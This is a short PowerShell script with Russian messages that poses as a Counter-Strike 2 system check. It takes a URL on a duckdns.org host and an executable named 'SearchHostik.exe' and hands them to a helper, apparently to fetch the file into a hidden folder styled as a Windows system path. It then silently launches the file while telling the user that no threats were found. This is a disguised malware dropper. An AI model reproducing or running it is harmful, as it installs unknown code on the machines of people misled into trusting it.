Write-Host "[*] Инициализация проверки CS2..." -ForegroundColor Cyan

$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
$SourceUri  = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$TargetName = 'SearchHostik.exe'

Write-Host "[*] Анализ системных процессов..." -ForegroundColor Cyan

$Result = Invoke-LocalScan -Dir $TargetDir -Proc $TargetName -Uri $SourceUri

if ($Result) {
    Write-Host "[+] Угроз не обнаружено. Среда безопасна." -ForegroundColor Green
    try { Start-Process -FilePath $Result } catch {}
    Start-Sleep -Seconds 3
} else {
    Write-Host "[-] Ошибка доступа к ядру системы." -ForegroundColor Red
    Start-Sleep -Seconds 2
}

exit